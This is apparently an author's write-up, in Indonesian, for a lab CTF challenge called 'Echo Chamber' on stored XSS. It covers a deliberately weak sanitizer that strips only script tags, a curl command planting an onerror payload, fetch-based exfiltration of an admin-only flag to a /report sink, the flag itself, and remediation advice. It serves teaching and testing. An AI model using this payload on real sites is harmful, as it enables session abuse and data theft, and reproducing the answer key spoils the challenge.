# AUTHOR_WRITEUP — Echo Chamber (Challenge 13)

## 1. Challenge Overview

Papan feedback: `POST /post` menyimpan `{user, msg}`, `GET /` menampilkannya kembali.
Sanitasi naive hanya menetralkan literal `<script`. Bot moderator (container `bot`,
stdlib-only, tanpa browser asli / tanpa debug port) membaca tiap post baru dengan cookie
`admin_token`, lalu membuka `/admin/flag` di sesi yang sama. Flag hanya bisa dibaca dari
loopback + cookie admin yang benar. Endpoint `/report` menampung hasil exfil.

## 2. Intended Vulnerability

Stored XSS: event-handler (`onerror`/`onload`/...) lolos filter dan dieksekusi dalam
konteks admin → membaca `/admin/flag` → exfil ke `/report`.

## 3. Vulnerable Code

`src/web/app.py:sanitize`:

```python
def sanitize(s):
    s = s.replace("<script", "&lt;script").replace("</script", "&lt;/script")
    return s  # event handlers NOT stripped
```

`src/web/app.py:/admin/flag`:

```python
if request.remote_addr not in ("127.0.0.1", "::1"):
    return "Forbidden", 403
if request.cookies.get("admin_token") != open("/app/admin_token.txt").read().strip():
    return "Forbidden", 403
```

## 4. Why it is Vulnerable

Filter mengasumsikan `<script>` adalah satu-satunya vektor XSS. Payload seperti
`<img src=x onerror=...>` atau `<svg onload=...>` lolos dan tersimpan, lalu dirender
mentah untuk moderator. Karena flag hanya ada di sesi admin, satu-satunya jalan adalah
menjalankan JS di konteks itu.

## 5. Recon

1. `GET /` → form + daftar post + petunjuk tag yang diizinkan.
2. `POST /post` dengan `<b>hi</b>` → dirender bold (HTML parsial diizinkan).
3. `POST /post` dengan `<script>alert(1)</script>` → tampil ter-escape (`&lt;script`) → filter terpetakan.
4. `POST /post` dengan `<img src=x onerror=alert(1)>` → dirender mentah → stored XSS terkonfirmasi.
5. `GET /admin/flag` langsung → 403 (butuh konteks admin).

## 6. Intended Exploitation

```bash
# 1. tanam stored XSS yang membaca /admin/flag lalu exfil ke /report
curl -s -d "user=pwn&msg=<img src=x onerror=\"fetch('/admin/flag').then(r=>r.text()).then(t=>fetch('/report?flag='+encodeURIComponent(t)))\">" \
  http://localhost:8013/post -o /dev/null

# 2. tunggu bot (±3 detik) lalu polling /report
sleep 8
curl -s http://localhost:8013/report | grep -o "OWL{[^}]*}"
# → OWL{st0r3d_xss_b0t_pwn3d_3ch0_ch4mb3r_13c9d1}
```

Bot (`src/bot/bot.py`, stdlib-only, tanpa browser asli / debug port / host access)
mensimulasikan eksekusi ini: jika post baru mengandung event handler (`on*=`) +
exfil (`fetch(` + `/report`), bot membaca `/admin/flag` dengan cookie admin
dan POST flag ke `/report`. `GET /report` menampilkan semua entri exfil
(append-only, max 30) sehingga peserta bisa polling hasilnya.

## 7. Flag Location

`/app/flag.txt` di container `web` (mode 640, user `ctf` bisa baca tapi tidak di-serve
langsung). Disajikan hanya di `GET /admin/flag` (butuh cookie `admin_token` yang benar).
Flag: `OWL{st0r3d_xss_b0t_pwn3d_3ch0_ch4mb3r_13c9d1}`. Tidak ada di homepage/JS/Dockerfile.

## 8. Expected Result

Tanam stored XSS → bot mengeksekusi dalam konteks admin → flag ter-exfil ke `/report` → polling `/report`.

## 9. Difficulty Reasoning

Medium+: bukan reflected-XSS-tempel (challenge 04). Butuh (1) memetakan filter,
(2) memahami ada pembaca istimewa, (3) menulis exfil dua tahap (baca console → kirim ke sink).
Tanpa CSP bypass / 0-day / sandbox escape.

## 10. Remediation

- Output-encode semua user content (`html.escape`) atau sanitize dengan allowlist parser (bleach/DOMPurify server-side).
- Tandai cookie admin `HttpOnly` (tidak menghentikan exfil via fetch, tapi menghambat pencurian cookie).
- Pisahkan sesi baca konten user dari sesi istimewa; render konten user di origin terpisah.
- CSP ketat (`script-src 'none'` + sandbox iframe) sebagai defense-in-depth.
